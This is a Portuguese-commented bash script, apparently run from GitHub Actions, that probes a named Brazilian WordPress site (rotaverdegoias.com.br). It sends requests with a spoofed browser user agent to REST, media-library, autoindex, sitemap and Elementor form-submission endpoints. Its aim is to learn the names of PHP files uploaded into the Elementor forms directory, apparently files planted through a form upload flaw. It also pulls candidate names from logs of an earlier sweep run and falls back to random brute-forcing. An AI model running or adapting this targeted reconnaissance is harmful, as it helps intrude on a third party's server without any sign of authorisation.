#!/usr/bin/env bash
# probe-rest.sh — RVG (rotaverdegoias.com.br): procurar ATALHO que revele os
# nomes de /wp-content/uploads/elementor/forms/<hex13>.php sem varrer 16^5.
# Roda no GitHub Actions (ubuntu-latest). ~26 requests, UA Chrome/131.
# Loguea cada probe como:  == [label] <url> => <http_code> <size>  + corpo[0:300]
set -u
BASE="https://rotaverdegoias.com.br"
FORMS="$BASE/wp-content/uploads/elementor/forms/"
UA="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36"
OUT="/tmp/rvg-rest"
rm -rf "$OUT"; mkdir -p "$OUT"
LOG="$OUT/rest.log"
: > "$LOG"
N=0
LAST=""

say(){ printf '%s\n' "$*" | tee -a "$LOG"; }

probe(){ # $1=label  $2=url  [curl extra args]
  local label="$1" url="$2"; shift 2
  N=$((N+1))
  local tag; tag="$(printf '%02d' "$N")"
  LAST="$OUT/$tag.body"
  local meta hdr
  meta="$(curl -s -D "$OUT/$tag.hdr" -o "$LAST" -w '%{http_code} %{size_download}' --max-time 25 -A "$UA" "$@" "$url" 2>/dev/null)" || meta="ERR 0"
  hdr="$(grep -iE '^(x-wp-total|x-wp-totalpages|link|server|content-type|x-hcdn|cf-ray):' "$OUT/$tag.hdr" 2>/dev/null | tr -d '\r' | paste -sd'; ' -)"
  say ""
  say "== [$(printf '%02d' "$N") $label] $url => $meta"
  if [[ -n "$hdr" ]]; then say "-- hdr: $hdr"; fi
  local b300; b300="$(head -c 300 "$LAST" 2>/dev/null | tr '\n\r\t' '   ')"
  say "-- body300: $b300"
}

jqok(){ jq -e "$1" "$2" >/dev/null 2>&1; }

media_report(){ # $1=label
  if jqok 'type=="array"' "$LAST"; then
    local n hits
    n="$(jq 'length' "$LAST")"
    jq -r '.[] | (.source_url // empty)' "$LAST" > "$OUT/urls.$1" 2>/dev/null || true
    grep -iE '/forms/|\.php' "$OUT/urls.$1" > "$OUT/forms.$1.txt" 2>/dev/null || true
    hits="$(wc -l < "$OUT/forms.$1.txt" | tr -d ' ')"
    say "-- [$1] itens=$n  source_urls c/ forms|.php: $hits"
    head -25 "$OUT/forms.$1.txt" | tee -a "$LOG" || true
    say "-- [$1] primeiras source_urls:"
    head -8 "$OUT/urls.$1" | tee -a "$LOG" || true
  else
    say "-- [$1] corpo NAO e array JSON"
  fi
}

say "### probe-rest: atalhos REST/diretorio p/ revelar forms/*.php (UA Chrome/131)"
say "### base=$BASE"
say "### forms=$FORMS"

# ---------- 1) indice de rotas ----------
probe "wpjson-root" "$BASE/wp-json/"
if jqok '.routes' "$LAST"; then
  jq -r '.routes | keys[]' "$LAST" > "$OUT/routes.all" 2>/dev/null || true
  grep -iE 'elementor|form|media|upload' "$OUT/routes.all" > "$OUT/routes.match" || true
  say "-- namespaces: $(jq -r '(.namespaces // []) | join(", ")' "$LAST" 2>/dev/null)"
  say "-- total rotas: $(wc -l < "$OUT/routes.all" | tr -d ' ')  matches(elementor|form|media|upload): $(wc -l < "$OUT/routes.match" | tr -d ' ')"
  head -40 "$OUT/routes.match" | tee -a "$LOG" || true
  say "-- rotas contendo 'form' (lista COMPLETA):"
  grep -i 'form' "$OUT/routes.match" | tee -a "$LOG" || true
  say "-- refs 'forms/' cru no indice wp-json:"
  grep -oiE "[^\"' <>]*forms/[^\"' <>]*" "$LAST" 2>/dev/null | sort -u | head -15 | tee -a "$LOG" || true
else
  say "-- wp-json NAO retornou JSON de rotas (jschallenge/WAF?)"
fi

# ---------- 2) media library ----------
probe "media-search-php" "$BASE/wp-json/wp/v2/media?per_page=100&search=.php"
media_report "media-search-php"
probe "media-all-100" "$BASE/wp-json/wp/v2/media?per_page=100"
media_report "media-all-100"
probe "media-20" "$BASE/wp-json/wp/v2/media?per_page=20"
media_report "media-20"
probe "media-search-forms" "$BASE/wp-json/wp/v2/media?per_page=100&search=forms"
media_report "media-search-forms"
probe "media-oldest-100" "$BASE/wp-json/wp/v2/media?per_page=100&orderby=id&order=asc"
media_report "media-oldest-100"
probe "media-search-elem" "$BASE/wp-json/wp/v2/media?per_page=100&search=elementor"
media_report "media-search-elem"

# ---------- 3) rotas dos plugins ----------
probe "elpro-v1" "$BASE/wp-json/elementor-pro/v1/"
if jqok '.routes' "$LAST"; then jq -r '.routes | keys[]' "$LAST" | head -30 | tee -a "$LOG" || true; fi
probe "el-v1" "$BASE/wp-json/elementor/v1/"
if jqok '.routes' "$LAST"; then jq -r '.routes | keys[]' "$LAST" | head -30 | tee -a "$LOG" || true; fi
probe "elpro-form-submissions" "$BASE/wp-json/elementor-pro/v1/form-submissions"
if jqok '.routes' "$LAST"; then jq -r '.routes | keys[]' "$LAST" | head -10 | tee -a "$LOG" || true; fi
probe "post-types" "$BASE/wp-json/wp/v2/types"
if jqok '.' "$LAST"; then jq -r 'keys[]' "$LAST" | tee -a "$LOG" || true; fi

# ---------- 4) autoindex survive? ----------
probe "autoindex-CM" "$FORMS?C=M;O=A"
if grep -qE 'href="[^"]+\.php"' "$LAST" 2>/dev/null; then
  grep -oE 'href="[^"]+"' "$LAST" | sed 's/href="//; s/"$//' > "$OUT/autoindex.hrefs"
  say "-- AUTOINDEX VIVO: $(wc -l < "$OUT/autoindex.hrefs" | tr -d ' ') hrefs"
  head -25 "$OUT/autoindex.hrefs" | tee -a "$LOG" || true
fi
probe "autoindex-SN" "$FORMS?S=N"
if grep -qE 'href="[^"]+\.php" ' "$LAST" 2>/dev/null || grep -qE 'href="[^"]+\.php"' "$LAST" 2>/dev/null; then
  grep -oE 'href="[^"]+"' "$LAST" | sed 's/href="//; s/"$//' > "$OUT/autoindex2.hrefs"
  say "-- AUTOINDEX(S=N) VIVO: $(wc -l < "$OUT/autoindex2.hrefs" | tr -d ' ') hrefs"
  head -25 "$OUT/autoindex2.hrefs" | tee -a "$LOG" || true
fi

# ---------- 5) diretorio direto ----------
probe "forms-dir" "$FORMS"

# ---------- 6) sitemaps / robots ----------
probe "sitemap" "$BASE/sitemap.xml"
grep -oiE '<loc>[^<]*</loc>' "$LAST" 2>/dev/null | head -15 | tee -a "$LOG" || true
grep -oiE "[^\"' <>]*forms[^\"' <>]*\.php[^\"' <>]*" "$LAST" 2>/dev/null | sort -u | head -15 > "$OUT/sitemap.forms" || true
if [[ -s "$OUT/sitemap.forms" ]]; then say "-- sitemap referencia forms/*.php:"; tee -a "$LOG" < "$OUT/sitemap.forms"; fi
probe "sitemap-index" "$BASE/sitemap_index.xml"
grep -oiE '<loc>[^<]*</loc>' "$LAST" 2>/dev/null | head -20 | tee -a "$LOG" || true
probe "wp-sitemap" "$BASE/wp-sitemap.xml"
grep -oiE '<loc>[^<]*</loc>' "$LAST" 2>/dev/null | head -20 | tee -a "$LOG" || true
probe "robots" "$BASE/robots.txt"
grep -iE 'sitemap|forms' "$LAST" 2>/dev/null | head -10 | tee -a "$LOG" || true

# ---------- 7) pagina do form (47) ----------
probe "page47" "$BASE/wp-json/wp/v2/pages/47"
LINK=""
if jqok '.id' "$LAST"; then
  say "-- page47: $(jq -r '"id=\(.id) slug=\(.slug) status=\(.status) link=\(.link)"' "$LAST")"
  jq -r '.content.rendered // empty' "$LAST" > "$OUT/page47.content" 2>/dev/null || true
  grep -oiE "[^\"' <>]*\.php" "$OUT/page47.content" 2>/dev/null | sort -u | head -20 | tee -a "$LOG" || true
  eb="$(grep -oi 'elementor' "$OUT/page47.content" 2>/dev/null | wc -l | tr -d ' ')"
  say "-- page47 content: bytes=$(wc -c < "$OUT/page47.content" | tr -d ' ')  mencoes-elementor=$eb"
  LINK="$(jq -r '.link' "$LAST")"
fi
if [[ -n "$LINK" ]]; then
  probe "page47-rendered" "$LINK" -L
  grep -oiE "[^\"' <>]*forms/[^\"' <>]*\.php" "$LAST" 2>/dev/null | sort -u | head -25 | tee -a "$LOG" || true
  grep -oiE "[^\"' <>]*forms/[^\"' <>]*\.php" "$LAST" 2>/dev/null | sort -u | head -25 > "$OUT/rendered.forms"
  say "-- rendered: refs forms/*.php unicas=$(wc -l < "$OUT/rendered.forms" 2>/dev/null | tr -d ' ')"
fi

# ---------- fallback rest_route (WAF pode barrar /wp-json/) ----------
probe "restroute-media" "$BASE/?rest_route=/wp/v2/media&per_page=100&search=.php"
media_report "restroute-media"

# ---------- 8) rotas /elementor/v1/forms* (reveladas pelo indice round 1) ----------
probe "el-forms" "$BASE/wp-json/elementor/v1/forms"
if jqok 'type=="array"' "$LAST"; then
  say "-- [el-forms] itens=$(jq 'length' "$LAST")"
  jq -r '.[] | [ (.id // "?"), (.name // .title // .form_name // .post_title // .label // "?") ] | join("\t")' "$LAST" 2>/dev/null > "$OUT/forms.el-forms.tsv" || true
  head -25 "$OUT/forms.el-forms.tsv" | tee -a "$LOG" || true
  say "-- [el-forms] item cru [0]:"
  jq -c '.[0] // empty' "$LAST" 2>/dev/null | head -c 400 | tee -a "$LOG"; echo
elif jqok '.' "$LAST"; then
  say "-- [el-forms] resposta NAO-array:"
  head -c 400 "$LAST" | tee -a "$LOG"; echo
fi
probe "el-form-submissions" "$BASE/wp-json/elementor/v1/form-submissions?per_page=100"
if jqok 'type=="array"' "$LAST"; then
  say "-- [el-form-submissions] itens=$(jq 'length' "$LAST")"
  jq -c '.[0] // empty' "$LAST" 2>/dev/null | head -c 400 | tee -a "$LOG"; echo
fi
probe "el-form-sub-export" "$BASE/wp-json/elementor/v1/form-submissions/export"
head -c 300 "$LAST" 2>/dev/null | tr '\n' ' ' | tee -a "$LOG"; echo

# ---------- 9) nomes citados em runs anteriores do rvg-sweep (log via API) ----------
if [[ -n "${GITHUB_TOKEN:-}" && -n "${GITHUB_REPOSITORY:-}" ]]; then
  gh(){ curl -s --max-time 20 -H "Authorization: Bearer $GITHUB_TOKEN" -H "Accept: application/vnd.github+json" "$1" 2>/dev/null; }
  srun="$(gh "$GITHUB_API_URL/repos/$GITHUB_REPOSITORY/actions/workflows/rvg-sweep.yml/runs?per_page=3" | jq -r '.workflow_runs[0].id // empty' 2>/dev/null)"
  if [[ -n "$srun" ]]; then
    sjid="$(gh "$GITHUB_API_URL/repos/$GITHUB_REPOSITORY/actions/runs/$srun/jobs" | jq -r '.jobs[0].id // empty' 2>/dev/null)"
    if [[ -n "$sjid" ]]; then
      gh "$GITHUB_API_URL/repos/$GITHUB_REPOSITORY/actions/jobs/$sjid/logs" > "$OUT/sweep.log.gh" 2>/dev/null || true
      grep -oE 'forms/[0-9a-f]{8,16}\.php' "$OUT/sweep.log.gh" 2>/dev/null | sed 's|forms/||' | sort -u | head -30 > "$OUT/sweeplog.forms" || true
      say "-- log rvg-sweep run#$srun: $(wc -c < "$OUT/sweep.log.gh" 2>/dev/null | tr -d ' ') bytes; nomes forms/*.php citados: $(wc -l < "$OUT/sweeplog.forms" 2>/dev/null | tr -d ' ')"
      head -20 "$OUT/sweeplog.forms" | tee -a "$LOG" || true
    fi
  fi
fi

# ---------- VEREDITO ----------
say ""
say "########## VEREDITO ##########"
say "-- requests totais: $N"
FOUND=0
for f in "$OUT"/forms.*.txt "$OUT"/forms.*.tsv "$OUT"/autoindex*.hrefs "$OUT"/sitemap.forms "$OUT"/rendered.forms "$OUT"/sweeplog.forms; do
  [[ -s "$f" ]] || continue
  cnt="$(wc -l < "$f" | tr -d ' ')"
  say "-- FONTE $(basename "$f"): $cnt nome(s)"
  head -20 "$f" | tee -a "$LOG" || true
  FOUND=$((FOUND+1))
done
if (( FOUND > 0 )); then
  say "-- VEREDITO: SIM — existe rota que revela nomes de forms/*.php (fontes acima)"
  say "-- nomes uniqid candidatos (todas as fontes, ate 20):"
  cat "$OUT"/forms.*.txt "$OUT"/forms.*.tsv "$OUT"/autoindex*.hrefs "$OUT"/sitemap.forms "$OUT"/rendered.forms "$OUT"/sweeplog.forms 2>/dev/null \
    | sed 's/.*\///' | grep -oE '[0-9a-f]{6,16}\.php' | sort -u | head -20 | tee -a "$LOG" || true
else
  say "-- VEREDITO: NAO — nenhuma rota revelou nomes; varredura aleatoria segue o caminho"
fi
say "-- fim"